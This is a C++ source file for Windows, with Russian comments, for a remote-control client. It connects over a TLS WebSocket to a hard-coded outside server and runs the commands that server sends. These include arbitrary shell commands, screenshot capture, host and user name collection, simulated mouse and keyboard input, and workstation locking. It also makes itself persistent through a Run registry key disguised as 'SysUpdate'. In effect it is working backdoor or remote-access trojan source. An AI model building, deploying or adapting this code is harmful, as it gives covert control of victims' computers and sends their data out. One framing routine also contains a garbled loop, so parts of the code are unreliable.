// C++20, Windows x64, MSVC. Winsock2 + SChannel. Без внешних библиотек.
// Подключается к wss://rcosmos.onrender.com/ws?role=client
// Команды: exec, sysinfo, open_url, lock, msg, mouse, key, screenshot, persist
#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <schannel.h>
#include <security.h>
#include <shellapi.h>
#include <string>
#include <vector>
#include <thread>
#include <atomic>
#include <sstream>
#include <cstdio>
#include <cstring>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "secur32.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")

static const char* WS_HOST = "rcosmos.onrender.com";
static const wchar_t* WS_HOST_W = L"rcosmos.onrender.com";
static const char* WS_PORT = "443";
static const char* WS_PATH = "/ws?role=client";

// ---------- base64 ----------
static std::string b64(const std::vector<unsigned char>& data) {
    static const char* T = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string out;
    out.reserve(((data.size() + 2) / 3) * 4);
    size_t i = 0;
    while (i + 3 <= data.size()) {
        unsigned v = (data[i] << 16) | (data[i+1] << 8) | data[i+2];
        out += T[(v >> 18) & 63]; out += T[(v >> 12) & 63];
        out += T[(v >> 6) & 63];  out += T[v & 63];
        i += 3;
    }
    if (i + 1 == data.size()) {
        unsigned v = data[i] << 16;
        out += T[(v >> 18) & 63]; out += T[(v >> 12) & 63]; out += "==";
    } else if (i + 2 == data.size()) {
        unsigned v = (data[i] << 16) | (data[i+1] << 8);
        out += T[(v >> 18) & 63]; out += T[(v >> 12) & 63];
        out += T[(v >> 6) & 63]; out += "=";
    }
    return out;
}

// ---------- json escape ----------
static std::string esc(const std::string& s) {
    std::string o; o.reserve(s.size() + 16);
    for (unsigned char c : s) {
        switch (c) {
            case '"':  o += "\\\""; break;
            case '\\': o += "\\\\"; break;
            case '\n': o += "\\n"; break;
            case '\r': o += "\\r"; break;
            case '\t': o += "\\t"; break;
            default:
                if (c < 0x20) { char b[8]; snprintf(b, sizeof(b), "\\u%04x", c); o += b; }
                else o.push_back((char)c);
        }
    }
    return o;
}

static std::string find_val(const std::string& j, const std::string& key) {
    size_t p = j.find("\"" + key + "\"");
    if (p == std::string::npos) return "";
    p = j.find(':', p); if (p == std::string::npos) return "";
    while (p + 1 < j.size() && (j[p+1] == ' ' || j[p+1] == '\t')) ++p;
    if (p + 1 < j.size() && j[p+1] == '"') {
        size_t s = p + 2, e = s;
        while (e < j.size() && j[e] != '"') {
            if (j[e] == '\\' && e + 1 < j.size()) e += 2; else ++e;
        }
        return j.substr(s, e - s);
    }
    // number/bool
    size_t s = p + 1, e = s;
    while (e < j.size() && j[e] != ',' && j[e] != '}') ++e;
    return j.substr(s, e - s);
}

// ---------- command exec ----------
static std::string run_cmd(const std::string& cmd) {
    FILE* f = _popen(("cmd.exe /c " + cmd + " 2>&1").c_str(), "r");
    if (!f) return "popen failed";
    std::string out; char buf[4096];
    while (fgets(buf, sizeof(buf), f)) out += buf;
    _pclose(f);
    return out;
}

static std::string sysinfo() {
    char host[256]; DWORD sz = sizeof(host); GetComputerNameA(host, &sz);
    char user[256]; DWORD usz = sizeof(user); GetUserNameA(user, &usz);
    return std::string("host=") + host + " user=" + user;
}

// ---------- screenshot BMP -> base64 ----------
static std::string screenshot_b64() {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(nullptr);
    HDC mem = CreateCompatibleDC(hdc);
    HBITMAP bmp = CreateCompatibleBitmap(hdc, w, h);
    SelectObject(mem, bmp);
    BitBlt(mem, 0, 0, w, h, hdc, 0, 0, SRCCOPY);

    BITMAPINFOHEADER bi{};
    bi.biSize = sizeof(BITMAPINFOHEADER);
    bi.biWidth = w;
    bi.biHeight = -h; // top-down
    bi.biPlanes = 1;
    bi.biBitCount = 24;
    bi.biCompression = BI_RGB;

    int stride = ((w * 3 + 3) / 4) * 4;
    std::vector<unsigned char> pixels(stride * h);
    GetDIBits(mem, bmp, 0, h, pixels.data(), (BITMAPINFO*)&bi, DIB_RGB_COLORS);

    std::string b64pix = b64(pixels);
    std::ostringstream meta;
    meta << "{\"w\":" << w << ",\"h\":" << h << ",\"stride\":" << stride
         << ",\"b64\":\"" << b64pix << "\"}";

    DeleteObject(bmp); DeleteDC(mem); ReleaseDC(nullptr, hdc);
    return meta.str();
}

static void press_key(const std::string& key) {
    if (key == "Enter") { keybd_event(VK_RETURN, 0, 0, 0); keybd_event(VK_RETURN, 0, KEYEVENTF_KEYUP, 0); }
    else if (key == "Backspace") { keybd_event(VK_BACK, 0, 0, 0); keybd_event(VK_BACK, 0, KEYEVENTF_KEYUP, 0); }
    else if (key == "Tab") { keybd_event(VK_TAB, 0, 0, 0); keybd_event(VK_TAB, 0, KEYEVENTF_KEYUP, 0); }
    else if (key == "Escape") { keybd_event(VK_ESCAPE, 0, 0, 0); keybd_event(VK_ESCAPE, 0, KEYEVENTF_KEYUP, 0); }
    else if (key == "ArrowUp") { keybd_event(VK_UP, 0, 0, 0); keybd_event(VK_UP, 0, KEYEVENTF_KEYUP, 0); }
    else if (key == "ArrowDown") { keybd_event(VK_DOWN, 0, 0, 0); keybd_event(VK_DOWN, 0, KEYEVENTF_KEYUP, 0); }
    else if (key == "ArrowLeft") { keybd_event(VK_LEFT, 0, 0, 0); keybd_event(VK_LEFT, 0, KEYEVENTF_KEYUP, 0); }
    else if (key == "ArrowRight") { keybd_event(VK_RIGHT, 0, 0, 0); keybd_event(VK_RIGHT, 0, KEYEVENTF_KEYUP, 0); }
    else if (key == " ") { keybd_event(VK_SPACE, 0, 0, 0); keybd_event(VK_SPACE, 0, KEYEVENTF_KEYUP, 0); }
    else if (key.size() == 1) {
        SHORT vk = VkKeyScanA(key[0]);
        if (vk != -1) {
            keybd_event((BYTE)(vk & 0xFF), 0, 0, 0);
            keybd_event((BYTE)(vk & 0xFF), 0, KEYEVENTF_KEYUP, 0);
        }
    }
}

// ---------- TLS over SChannel ----------
struct Tls {
    SOCKET sock = INVALID_SOCKET;
    CredHandle cred{};
    CtxtHandle ctx{};
    bool has_cred = false, has_ctx = false;
    SecPkgContext_StreamSizes sizes{};

    bool connect(const char* host, const char* port) {
        addrinfo hints{}, *res = nullptr;
        hints.ai_family = AF_INET; hints.ai_socktype = SOCK_STREAM;
        if (getaddrinfo(host, port, &hints, &res) != 0) return false;
        sock = socket(res->ai_family, res->ai_socktype, res->ai_protocol);
        if (connect(sock, res->ai_addr, (int)res->ai_addrlen) != 0) {
            freeaddrinfo(res); sock = INVALID_SOCKET; return false;
        }
        freeaddrinfo(res);

        SCHANNEL_CRED sc{};
        sc.dwVersion = SCHANNEL_CRED_VERSION;
        sc.grbitEnabledProtocols = SP_PROT_TLS1_2_CLIENT;
        sc.dwFlags = SCH_CRED_AUTO_CRED_VALIDATION | SCH_CRED_NO_DEFAULT_CREDS;
        TimeStamp ts{};
        if (AcquireCredentialsHandleA(nullptr, UNISP_NAME_A, SECPKG_CRED_OUTBOUND,
                nullptr, &sc, nullptr, nullptr, &cred, &ts) != SEC_E_OK) return false;
        has_cred = true;

        SecBuffer out{}; out.BufferType = SECBUFFER_TOKEN;
        SecBufferDesc outd{ SECBUFFER_VERSION, 1, &out };
        DWORD flags = ISC_REQ_USE_SUPPLIED_CREDS | ISC_REQ_ALLOCATE_MEMORY |
                      ISC_REQ_CONFIDENTIALITY | ISC_REQ_STREAM;
        if (InitializeSecurityContextA(&cred, nullptr, (SEC_CHAR*)host, flags, 0, 0,
                nullptr, 0, &ctx, &outd, &flags, &ts) != SEC_I_CONTINUE_NEEDED)
            return false;
        has_ctx = true;

        if (send(sock, (char*)out.pvBuffer, out.cbBuffer, 0) <= 0) return false;
        FreeContextBuffer(out.pvBuffer);

        // handshake loop
        while (true) {
            char buf[16384];
            int r = recv(sock, buf, sizeof(buf), 0);
            if (r <= 0) return false;
            SecBuffer in[2]{};
            in[0].BufferType = SECBUFFER_TOKEN; in[0].pvBuffer = buf; in[0].cbBuffer = r;
            in[1].BufferType = SECBUFFER_EMPTY;
            SecBuffer out2{}; out2.BufferType = SECBUFFER_TOKEN;
            SecBufferDesc ind{ SECBUFFER_VERSION, 2, in };
            SecBufferDesc outd2{ SECBUFFER_VERSION, 1, &out2 };
            SECURITY_STATUS st = InitializeSecurityContextA(&cred, &ctx, (SEC_CHAR*)host,
                0, 0, 0, &ind, 0, nullptr, &outd2, &flags, &ts);
            if (out2.cbBuffer > 0) {
                send(sock, (char*)out2.pvBuffer, out2.cbBuffer, 0);
                FreeContextBuffer(out2.pvBuffer);
            }
            if (st == SEC_E_OK) break;
            if (st != SEC_I_CONTINUE_NEEDED && st != SEC_I_INCOMPLETE_CREDENTIALS) return false;
            if (in[1].BufferType == SECBUFFER_EXTRA) {
                // rare during handshake, ignore
            }
        }
        QueryContextAttributesA(&ctx, SECPKG_ATTR_STREAM_SIZES, &sizes);
        return true;
    }

    bool send_data(const std::string& data) {
        size_t off = 0;
        while (off < data.size()) {
            size_t chunk = std::min<size_t>(sizes.cbMaximumMessage, data.size() - off);
            std::vector<unsigned char> buf(sizes.cbHeader + chunk + sizes.cbTrailer);
            SecBuffer out[3]{};
            out[0].BufferType = SECBUFFER_STREAM_HEADER; out[0].pvBuffer = buf.data(); out[0].cbBuffer = sizes.cbHeader;
            out[1].BufferType = SECBUFFER_DATA; out[1].pvBuffer = buf.data() + sizes.cbHeader; out[1].cbBuffer = (unsigned long)chunk;
            out[2].BufferType = SECBUFFER_STREAM_TRAILER; out[2].pvBuffer = buf.data() + sizes.cbHeader + chunk; out[2].cbBuffer = sizes.cbTrailer;
            memcpy(out[1].pvBuffer, data.data() + off, chunk);
            SecBufferDesc d{ SECBUFFER_VERSION, 3, out };
            if (EncryptMessage(&ctx, 0, &d, 0) != SEC_E_OK) return false;
            size_t total = out[0].cbBuffer + out[1].cbBuffer + out[2].cbBuffer;
            if (send(sock, (char*)buf.data(), (int)total, 0) <= 0) return false;
            off += chunk;
        }
        return true;
    }

    // читает расшифрованные данные
    bool recv_data(std::string& out) {
        std::vector<unsigned char> buf(32768);
        int r = recv(sock, (char*)buf.data(), (int)buf.size(), 0);
        if (r <= 0) return false;
        while (true) {
            SecBuffer in[2]{};
            in[0].BufferType = SECBUFFER_DATA; in[0].pvBuffer = buf.data(); in[0].cbBuffer = r;
            in[1].BufferType = SECBUFFER_EMPTY;
            SecBufferDesc d{ SECBUFFER_VERSION, 2, in };
            SECURITY_STATUS st = DecryptMessage(&ctx, &d, 0, nullptr);
            if (st == SEC_E_OK) {
                if (in[0].BufferType == SECBUFFER_DATA)
                    out.append((char*)in[0].pvBuffer, in[0].cbBuffer);
                if (in[1].BufferType == SECBUFFER_DATA)
                    out.append((char*)in[1].pvBuffer, in[1].cbBuffer);
                if (in[1].BufferType == SECBUFFER_EXTRA && in[1].cbBuffer > 0) {
                    memmove(buf.data(), (unsigned char*)in[1].pvBuffer, in[1].cbBuffer);
                    r = (int)in[1].cbBuffer;
                    continue;
                }
                return true;
            }
            if (st == SEC_E_INCOMPLETE_MESSAGE) {
                int r2 = recv(sock, (char*)buf.data() + r, (int)buf.size() - r, 0);
                if (r2 <= 0) return false;
                r += r2;
                continue;
            }
            return false;
        }
    }
};

// ---------- WebSocket framing ----------
static std::string ws_mask(const std::string& s) {
    unsigned char mask[4] = {0x13, 0x37, 0xC0, 0xDE};
    std::string o; o.resize(s.size());
    for (size_t i = 0; i < s.size(); ++i) o[i] = s[i] ^ mask[i % 4];
    return o;
}

static std::string ws_frame(const std::string& msg) {
    std::string f;
    f.push_back((char)0x81);
    size_t n = msg.size();
    if (n < 126) f.push_back((char)(0x80 | n));
    else if (n < 65536) { f.push_back((char)(0x80 | 126)); f.push_back((char)((n >> 8) & 0xFF)); f.push_back((char)(n & 0xFF)); }
    else { f.push_back((char)(0x80 | 127)); for (int i = 7; i >= 0; --i) f.push_back((char)((n >> (i * 8)) & 0xFF)); }
    unsigned char mask[4] = {0x13, 0x37, 0xC0, 0xDE};
    f.append((char*)mask, 4);
    for (char c : msg) f.push_back(c ^ mask[&c - &msg[0] % 4]);
    // проще пересчитать
    f.resize(f.size() - msg.size());
    f.append((char*)mask, 4);
    for (size_t i = 0; i < msg.size(); ++i) f.push_back(msg[i] ^ mask[i % 4]);
    return f;
}

// буфер входящих WS-данных
static std::string ws_buf;

static bool ws_next(std::string& out) {
    while (ws_buf.size() >= 2) {
        unsigned char b0 = ws_buf[0], b1 = ws_buf[1];
        unsigned char op = b0 & 0x0F;
        bool masked = b1 & 0x80;
        uint64_t len = b1 & 0x7F;
        size_t off = 2;
        if (len == 126) { if (ws_buf.size() < 4) return false; len = ((unsigned char)ws_buf[2] << 8) | (unsigned char)ws_buf[3]; off = 4; }
        else if (len == 127) { if (ws_buf.size() < 10) return false; len = 0; for (int i = 0; i < 8; ++i) len = (len << 8) | (unsigned char)ws_buf[2 + i]; off = 10; }
        unsigned char mask[4] = {};
        if (masked) { if (ws_buf.size() < off + 4) return false; memcpy(mask, ws_buf.data() + off, 4); off += 4; }
        if (ws_buf.size() < off + len) return false;
        std::string payload = ws_buf.substr(off, (size_t)len);
        if (masked) for (size_t i = 0; i < payload.size(); ++i) payload[i] ^= mask[i % 4];
        ws_buf.erase(0, off + (size_t)len);
        if (op == 1) { out = payload; return true; }
        if (op == 8) return false;
        // ignore ping/pong/binary
    }
    return false;
}

static std::atomic<bool> running{true};
static Tls tls;

static void handle_cmd(const std::string& json) {
    std::string op = find_val(json, "op");
    std::string result; bool ok = true;
    if (op == "exec") {
        result = run_cmd(find_val(json, "cmd"));
    } else if (op == "sysinfo") {
        result = sysinfo();
    } else if (op == "open_url") {
        ShellExecuteA(nullptr, "open", find_val(json, "url").c_str(), nullptr, nullptr, SW_SHOWNORMAL);
        result = "ok";
    } else if (op == "lock") {
        LockWorkStation(); result = "locked";
    } else if (op == "msg") {
        MessageBoxA(nullptr, find_val(json, "text").c_str(), "notice", MB_OK); result = "shown";
    } else if (op == "mouse") {
        int x = atoi(find_val(json, "x").c_str());
        int y = atoi(find_val(json, "y").c_str());
        SetCursorPos(x, y);
        mouse_event(MOUSEEVENTF_LEFTDOWN, 0, 0, 0, 0);
        mouse_event(MOUSEEVENTF_LEFTUP, 0, 0, 0, 0);
        result = "clicked";
    } else if (op == "key") {
        press_key(find_val(json, "key")); result = "sent";
    } else if (op == "screenshot") {
        result = screenshot_b64();
    } else if (op == "persist") {
        char path[MAX_PATH]; GetModuleFileNameA(nullptr, path, MAX_PATH);
        HKEY k;
        RegOpenKeyA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", &k);
        RegSetValueExA(k, "SysUpdate", 0, REG_SZ, (const BYTE*)path, (DWORD)strlen(path) + 1);
        RegCloseKey(k);
        result = "persisted";
    } else {
        ok = false; result = "unknown_op";
    }

    std::string reply = "{\"type\":\"result\",\"op\":\"" + esc(op) +
                        "\",\"ok\":" + (ok ? "true" : "false") +
                        ",\"data\":\"" + esc(result) + "\"}";
    tls.send_data(ws_frame(reply));
}

int main() {
    WSADATA wsa; WSAStartup(MAKEWORD(2, 2), &wsa);

    while (running) {
        if (!tls.connect(WS_HOST, WS_PORT)) {
            std::this_thread::sleep_for(std::chrono::seconds(3));
            continue;
        }
        std::string req =
            "GET " + std::string(WS_PATH) + " HTTP/1.1\r\n"
            "Host: " + WS_HOST + "\r\n"
            "Upgrade: websocket\r\n"
            "Connection: Upgrade\r\n"
            "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
            "Sec-WebSocket-Version: 13\r\n\r\n";
        tls.send_data(req);

        // читаем HTTP-ответ до \r\n\r\n
        std::string resp;
        while (resp.find("\r\n\r\n") == std::string::npos) {
            if (!tls.recv_data(resp)) break;
        }
        if (resp.find("101") == std::string::npos) {
            closesocket(tls.sock); tls.sock = INVALID_SOCKET;
            std::this_thread::sleep_for(std::chrono::seconds(3));
            continue;
        }
        // остаток после заголовков — в ws_buf
        size_t p = resp.find("\r\n\r\n");
        ws_buf = (p != std::string::npos) ? resp.substr(p + 4) : "";

        std::string hello = "{\"type\":\"hello\",\"role\":\"client\",\"ua\":\"agent-win\",\"host\":\"win\"}";
        tls.send_data(ws_frame(hello));

        while (running) {
            std::string msg;
            if (ws_next(msg)) {
                if (msg.find("\"type\":\"cmd\"") != std::string::npos) handle_cmd(msg);
                continue;
            }
            std::string raw;
            if (!tls.recv_data(raw)) break;
            ws_buf += raw;
        }
        closesocket(tls.sock);
        tls.sock = INVALID_SOCKET;
        std::this_thread::sleep_for(std::chrono::seconds(3));
    }
    WSACleanup();
    return 0;
}
